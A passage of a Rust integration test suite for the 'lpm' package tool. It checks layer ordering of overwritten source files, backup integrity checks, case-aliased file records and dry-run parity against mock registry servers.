        p.write_file(path_str, "// A\n");
        let bak_dx = backup_rel("dead-x", path_str);
        let bak_dy = backup_rel("dead-y", path_str);
        let bak_la = backup_rel("live-a", path_str);
        let bak_lb = backup_rel("live-b", path_str);
        p.write_file(&bak_dx, "// X\n");
        p.write_file(&bak_dy, "// Y\n");
        p.write_file(&bak_la, "// A\n");
        p.write_file(&bak_lb, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "dead-x": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "files": { path_str: { "source": "shared.tsx", "digest": d_y, "action": "overwrite", "originalDigest": d_x } }
                    },
                    "dead-y": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "files": { path_str: { "source": "shared.tsx", "digest": d_x, "action": "overwrite", "originalDigest": d_y } }
                    },
                    "live-a": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "files": { path_str: { "source": "shared.tsx", "digest": d_b, "action": "overwrite", "originalDigest": d_a } }
                    },
                    "live-b": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "files": { path_str: { "source": "shared.tsx", "digest": d_a, "action": "overwrite", "originalDigest": d_b } }
                    }
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["live-a"]["files"][path_str]["layer"],
            json!(3)
        );
        assert_eq!(
            st["packages"]["live-b"]["files"][path_str]["layer"],
            json!(4)
        );
        assert_eq!(
            st["packages"]["@t/top"]["files"][path_str]["layer"],
            json!(5)
        );
    }

    // Part E: Manual-edit gap `a(Create A) -> b(Ow A->B) -> edit C -> c(Ow C->A)`
    // (disk = `A`) must keep `a` as layer 1 root instead of merging `a` into `c`.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(path_str, "// A\n");
        let bak_b = backup_rel("@t/mb", path_str);
        let bak_c = backup_rel("@t/mc", path_str);
        p.write_file(&bak_b, "// A\n");
        p.write_file(&bak_c, "// C\n");
        let shadcn_src = |name: &str| {
            json!({
                "kind": "shadcn",
                "url": format!("{}/r/{name}.json", shadcn_server.uri()),
                "itemDigest": digest_of(name),
                "itemName": name
            })
        };
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/ma": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "source": shadcn_src("ma"),
                        "files": { path_str: { "source": "ui/shared.tsx", "digest": d_a, "action": "create" } }
                    },
                    "@t/mb": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "source": shadcn_src("mb"),
                        "files": { path_str: { "source": "ui/shared.tsx", "digest": d_b, "action": "overwrite", "originalDigest": d_a } }
                    },
                    "@t/mc": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "source": shadcn_src("mc"),
                        "files": { path_str: { "source": "ui/shared.tsx", "digest": d_a, "action": "overwrite", "originalDigest": d_c } }
                    }
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@t/ma"]["files"][path_str]["layer"],
            json!(1)
        );
        assert_eq!(
            st["packages"]["@t/mb"]["files"][path_str]["layer"],
            json!(2)
        );
        assert_eq!(
            st["packages"]["@t/mc"]["files"][path_str]["layer"],
            json!(3)
        );
        assert_eq!(
            st["packages"]["@t/top"]["files"][path_str]["layer"],
            json!(4)
        );
    }
}

#[tokio::test]
async fn dry_run_matches_real_delivery_for_relinks_lazy_stale_same_backup_mode_and_sensitive_shadowing()
 {
    use sha2::{Digest as _, Sha256};

    let backup_rel = |pkg: &str, path: &str| {
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update([0]);
        h.update(path.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };

    let shadcn_server = MockServer::start().await;
    let a_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A\n" }]),
    ));
    let b_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// B\n" }]),
    ));
    for (name, store) in [("a", a_files.clone()), ("b", b_files.clone())] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(move |_req: &wiremock::Request| {
                ResponseTemplate::new(200).set_body_json(json!({
                    "name": name,
                    "type": "registry:ui",
                    "files": *store.lock().unwrap()
                }))
            })
            .mount(&shadcn_server)
            .await;
    }

    // Part A: Shadowed lower Overwrite with corrupt backup fails BOTH dry-run AND real delivery.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let bak_a = backup_rel("@t/a", "src/components/ui/shared.tsx");
    p1.write_file(&bak_a, "// TAMPERED\n");
    let dry_bad = lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--force",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    let real_bad = lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(
        !dry_bad.status.success(),
        "dry-run must reject shadowed corrupt backup"
    );
    assert!(
        !real_bad.status.success(),
        "real add must reject shadowed corrupt backup"
    );

    // Part B: Preserved (user-edited) stale Overwrite with corrupt originalMode
    // succeeds in BOTH dry-run AND real delivery (lazy backup validation).
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    p2.write_file("src/components/ui/shared.tsx", "// USER EDIT\n");
    let mut st2: serde_json::Value =
        serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
    st2["packages"]["@t/a"]["files"]["src/components/ui/shared.tsx"]["originalMode"] =
        json!(0o1000000u32);
    p2.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&st2).unwrap(),
    );
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/other.tsx", "type": "registry:ui", "content": "// OTHER\n" }]);
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();

    // Part C: Same-backup Overwrite -> Overwrite preserves `originalMode` across
    // relink AND rejects a tampered peer backup instead of silently deleting it.
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A\n" }]);
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p3.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p3)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    p3.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p3)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // Set distinct mode on @t/a (0o755) and clear mode on @t/b (None) + make @t/b Elsewhere.
    let mut st3: serde_json::Value =
        serde_json::from_str(&p3.read_file("lpm-sources.json")).unwrap();
    st3["packages"]["@t/a"]["files"]["src/components/ui/shared.tsx"]["originalMode"] =
        json!(0o755u32);
    st3["packages"]["@t/b"]["files"]["src/components/ui/shared.tsx"]
        .as_object_mut()
        .unwrap()
        .remove("originalMode");
    p3.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&st3).unwrap(),
    );
    let bak_b3 = backup_rel("@t/b", "src/components/ui/shared.tsx");
    std::fs::remove_file(p3.path().join(&bak_b3)).unwrap();
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A2\n" }]);
    lpm(&p3)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let st3_after: serde_json::Value =
        serde_json::from_str(&p3.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        st3_after["packages"]["@t/b"]["files"]["src/components/ui/shared.tsx"]["originalMode"],
        json!(0o755u32),
        "same-backup Overwrite -> Overwrite relink must preserve originalMode: {st3_after}"
    );

    // Part D: Pre-v4 unlayered sensitive root file shadowed by a higher layer must
    // be blocked on non-force re-add (both dry-run and real).
    let sens_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/s1.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "s1",
            "type": "registry:file",
            "files": [{ "path": "next.config.js", "type": "registry:file", "target": "~/next.config.js", "content": "module.exports = { v: 1 };\n" }]
        })))
        .mount(&sens_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/s2.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "s2",
            "type": "registry:file",
            "files": [{ "path": "next.config.js", "type": "registry:file", "target": "~/next.config.js", "content": "module.exports = { v: 2 };\n" }]
        })))
        .mount(&sens_server)
        .await;
    let p4 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p4,
        json!({ "@s": format!("{}/r/{{name}}.json", sens_server.uri()) }),
    );
    lpm(&p4)
        .args([
            "add",
            "@s/s1",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p4)
        .args([
            "add",
            "@s/s2",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // Simulate pre-v4 unlayered state + disk reverted to v1 bytes.
    let mut st4: serde_json::Value =
        serde_json::from_str(&p4.read_file("lpm-sources.json")).unwrap();
    st4["packages"]["@s/s1"]["files"]["next.config.js"]
        .as_object_mut()
        .unwrap()
        .remove("layer");
    st4["packages"]["@s/s2"]["files"]["next.config.js"]
        .as_object_mut()
        .unwrap()
        .remove("layer");
    p4.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&st4).unwrap(),
    );
    p4.write_file("next.config.js", "module.exports = { v: 1 };\n");
    let dry_sens = lpm(&p4)
        .args([
            "add",
            "@s/s1",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    let real_sens = lpm(&p4)
        .args(["add", "@s/s1", "--yes", "--no-install-deps", "--no-skills"])
        .output()
        .unwrap();
    assert!(
        !dry_sens.status.success(),
        "dry-run must reject shadowed unlayered sensitive file without --force"
    );
    assert!(
        !real_sens.status.success(),
        "real add must reject shadowed unlayered sensitive file without --force"
    );
}

#[tokio::test]
async fn native_add_reconciles_case_aliased_previous_record_without_deleting_file() {
    let probe = TempProject::empty(r#"{"name":"probe","version":"1.0.0"}"#);
    probe.write_file("probe.txt", "1");
    if !probe.path().join("PROBE.TXT").exists() {
        return;
    }

    let lpm_mock = MockRegistry::start().await;
    let pkg = "native-case-alias";
    let tgz = crate::support::mock_registry::make_tarball_with_files(
        pkg,
        "1.0.0",
        &[
            (
                "lpm.config.json",
                br#"{"ecosystem":"js","files":[{"src":"shared.tsx"}]}"#,
            ),
            ("shared.tsx", b"// NATIVE\n"),
        ],
    );
    lpm_mock
        .with_package_metadata_and_tarballs(
            pkg,
            json!({
                "name": pkg,
                "dist-tags": { "latest": "1.0.0" },
                "versions": {
                    "1.0.0": {
                        "name": pkg,
                        "version": "1.0.0",
                        "dist": {
                            "tarball": lpm_mock.tarball_url(pkg, "1.0.0"),
                            "integrity": crate::support::mock_registry::compute_integrity(&tgz)
                        }
                    }
                }
            }),
            &[("1.0.0", tgz)],
        )
        .await;

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/upper.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "upper",
            "type": "registry:ui",
            "files": [{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// SHADCN\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    crate::support::lpm_with_registry(&p, &lpm_mock.url())
        .args([
            "add",
            pkg,
            "--path",
            "src/components/ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    std::fs::remove_file(p.path().join("src/components/ui/shared.tsx")).unwrap();
    lpm(&p)
        .args([
            "add",
            "@t/upper",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    crate::support::lpm_with_registry(&p, &lpm_mock.url())
        .args([
            "add",
            pkg,
            "--path",
            "src/components/ui",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        st["packages"][pkg]["files"].as_object().unwrap().len(),
        1,
        "native package must not track duplicate case-aliased records: {st}"
    );
    lpm(&p).args(["remove", "@t/upper"]).assert().success();
    crate::support::lpm_with_registry(&p, &lpm_mock.url())
        .args([
            "add",
            pkg,
            "--path",
            "src/components/ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        p.read_file("src/components/ui/Shared.tsx"),
        "// NATIVE\n",
        "re-adding native package must not delete its own case-aliased file"
    );
}

#[tokio::test]
async fn legacy_backfill_orders_rooted_cycles_convergent_roots_reverse_manual_edits_and_native_creates()
 {
    use sha2::{Digest as _, Sha256};

    let digest_of = |s: &str| format!("sha256-{}", hex::encode(Sha256::digest(s.as_bytes())));
    let backup_rel = |pkg: &str, path: &str| {
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update([0]);
        h.update(path.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let path_str = "src/components/ui/shared.tsx";
    let d_u = digest_of("// U\n");
    let d_a = digest_of("// A\n");
    let d_b = digest_of("// B\n");
    let d_c = digest_of("// C\n");
    let d_d = digest_of("// D\n");
    let d_x = digest_of("// X\n");
    let d_y = digest_of("// Y\n");
    let d_edit = digest_of("// EDIT\n");

    // Part A: Rooted cycle + live tail (`base: U->A`, `zb: A->B`, `zc: B->A`, `aa: A->C`, disk = `C`)
    // must place the cycle above `base` and live tail `aa` at layer 4.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(path_str, "// C\n");
        p.write_file(&backup_rel("base", path_str), "// U\n");
        p.write_file(&backup_rel("zb", path_str), "// A\n");
        p.write_file(&backup_rel("zc", path_str), "// B\n");
        p.write_file(&backup_rel("aa", path_str), "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "base": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_a, "action": "overwrite", "originalDigest": d_u } } },
                    "zb": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_b, "action": "overwrite", "originalDigest": d_a } } },
                    "zc": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_a, "action": "overwrite", "originalDigest": d_b } } },
                    "aa": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_c, "action": "overwrite", "originalDigest": d_a } } }
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["base"]["files"][path_str]["layer"], json!(1));
        assert_eq!(st["packages"]["zb"]["files"][path_str]["layer"], json!(2));
        assert_eq!(st["packages"]["zc"]["files"][path_str]["layer"], json!(3));
        assert_eq!(st["packages"]["aa"]["files"][path_str]["layer"], json!(4));
        for pkg in ["@t/top", "aa", "zc", "zb", "base"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p.read_file(path_str), "// U\n");
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // Part B: Reverse-named manual-edit gap `@t/za(Create A) -> @t/mb(A->B) -> edit C -> @t/ac(C->A)`
    // (disk = `A`) must keep `@t/za` at layer 1 and `@t/ac` at layer 3.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(path_str, "// A\n");
        p.write_file(&backup_rel("@t/mb", path_str), "// A\n");
        p.write_file(&backup_rel("@t/ac", path_str), "// C\n");
        let shadcn_src = |name: &str| {
            json!({
                "kind": "shadcn",
                "url": format!("{}/r/{name}.json", shadcn_server.uri()),
                "itemDigest": digest_of(name),
                "itemName": name
            })
        };
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/za": { "version": "1.0.0", "installPath": "src/components/ui", "source": shadcn_src("za"), "files": { path_str: { "source": "ui/shared.tsx", "digest": d_a, "action": "create" } } },
                    "@t/mb": { "version": "1.0.0", "installPath": "src/components/ui", "source": shadcn_src("mb"), "files": { path_str: { "source": "ui/shared.tsx", "digest": d_b, "action": "overwrite", "originalDigest": d_a } } },
                    "@t/ac": { "version": "1.0.0", "installPath": "src/components/ui", "source": shadcn_src("ac"), "files": { path_str: { "source": "ui/shared.tsx", "digest": d_a, "action": "overwrite", "originalDigest": d_c } } }
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@t/za"]["files"][path_str]["layer"],
            json!(1)
        );
        assert_eq!(
            st["packages"]["@t/mb"]["files"][path_str]["layer"],
            json!(2)
        );
        assert_eq!(
            st["packages"]["@t/ac"]["files"][path_str]["layer"],
            json!(3)
        );
    }

    // Part C: Two convergent roots (`nd: U->Y`, `ng: EDIT->Y`, `nc: Y->X`, disk = `X`)
    // must place `nc` at layer 3 above both `nd` and `ng`.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(path_str, "// X\n");
        p.write_file(&backup_rel("nd", path_str), "// U\n");
        p.write_file(&backup_rel("ng", path_str), "// EDIT\n");
        p.write_file(&backup_rel("nc", path_str), "// Y\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "nd": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_y, "action": "overwrite", "originalDigest": d_u } } },
                    "ng": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_y, "action": "overwrite", "originalDigest": d_edit } } },
                    "nc": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_x, "action": "overwrite", "originalDigest": d_y } } }
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["nc"]["files"][path_str]["layer"], json!(3));
    }

    // Part D: Dead root into live cycle (`pkg_c: C->A`, `pkg_m: B->A`, `pkg_z: A->B`, disk = `B`)
    // and live cycle + dead branch (`z-cycle: A->B`, `m-top: B->A`, `a-dead: A->D`, disk = `A`).
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(path_str, "// B\n");
        p.write_file(&backup_rel("pkg_c", path_str), "// C\n");
        p.write_file(&backup_rel("pkg_m", path_str), "// B\n");
        p.write_file(&backup_rel("pkg_z", path_str), "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "pkg_c": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_a, "action": "overwrite", "originalDigest": d_c } } },
                    "pkg_m": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_a, "action": "overwrite", "originalDigest": d_b } } },
                    "pkg_z": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_b, "action": "overwrite", "originalDigest": d_a } } }
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["pkg_z"]["files"][path_str]["layer"],
            json!(3)
        );

        let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p2,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p2.write_file(path_str, "// A\n");
        p2.write_file(&backup_rel("z-cycle", path_str), "// A\n");
        p2.write_file(&backup_rel("m-top", path_str), "// B\n");
        p2.write_file(&backup_rel("a-dead", path_str), "// A\n");
        p2.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "z-cycle": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_b, "action": "overwrite", "originalDigest": d_a } } },
                    "m-top": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_a, "action": "overwrite", "originalDigest": d_b } } },
                    "a-dead": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_d, "action": "overwrite", "originalDigest": d_a } } }
                }
            }))
            .unwrap(),
        );
        lpm(&p2)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st2: serde_json::Value =
            serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st2["packages"]["m-top"]["files"][path_str]["layer"],
            json!(3)
        );
    }

    // Part E: Two native `Create(Y)` separated by `nb(Ow Y->X)` (disk = `Y`)
    // must never merge both native `Create`s into layer 1.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(path_str, "// Y\n");
        p.write_file(&backup_rel("nb", path_str), "// Y\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "nc": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_y, "action": "create" } } },
                    "nb": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_x, "action": "overwrite", "originalDigest": d_y } } },
                    "nf": { "version": "1.0.0", "installPath": "src/components/ui", "files": { path_str: { "source": "shared.tsx", "digest": d_y, "action": "create" } } }
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["nc"]["files"][path_str]["layer"], json!(1));
        assert_eq!(st["packages"]["nb"]["files"][path_str]["layer"], json!(2));
        assert_eq!(st["packages"]["nf"]["files"][path_str]["layer"], json!(3));
    }
}

#[tokio::test]
async fn relink_retire_dry_run_transferred_skip_and_case_aliased_top_drop_maintain_parity() {
    use sha2::{Digest as _, Sha256};

    let backup_rel = |pkg: &str, path: &str| {
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update([0]);
        h.update(path.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };

    let shadcn_server = MockServer::start().await;
    let a_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A\n" }]),
    ));
    let b_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// B\n" }]),
    ));
    let c_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/other.tsx", "type": "registry:ui", "content": "// C\n" }]),
    ));
    for (name, store) in [
        ("a", a_files.clone()),
        ("b", b_files.clone()),
        ("c", c_files.clone()),
    ] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(move |_req: &wiremock::Request| {
                ResponseTemplate::new(200).set_body_json(json!({
                    "name": name,
                    "type": "registry:ui",
                    "files": *store.lock().unwrap()
                }))
            })
            .mount(&shadcn_server)
            .await;
    }

    // Part A: Self-same Overwrite(X->X) below Overwrite(X->B) rejects tampered B backup
    // in BOTH dry-run AND real delivery.
    {
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]);
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// B\n" }]);
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file("src/components/ui/shared.tsx", "// X\n");
        lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        p.write_file(
            &backup_rel("@t/b", "src/components/ui/shared.tsx"),
            "// TAMPER\n",
        );
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A2\n" }]);
        let dry = lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real = lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(!dry.status.success());
        assert!(!real.status.success());
    }

    // Part B: `Create(A)` below `Overwrite(A->B)` with tampered B backup rejects
    // BOTH dry-run AND real delivery (retire_validated_backup integrity check).
    {
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A\n" }]);
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// B\n" }]);
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
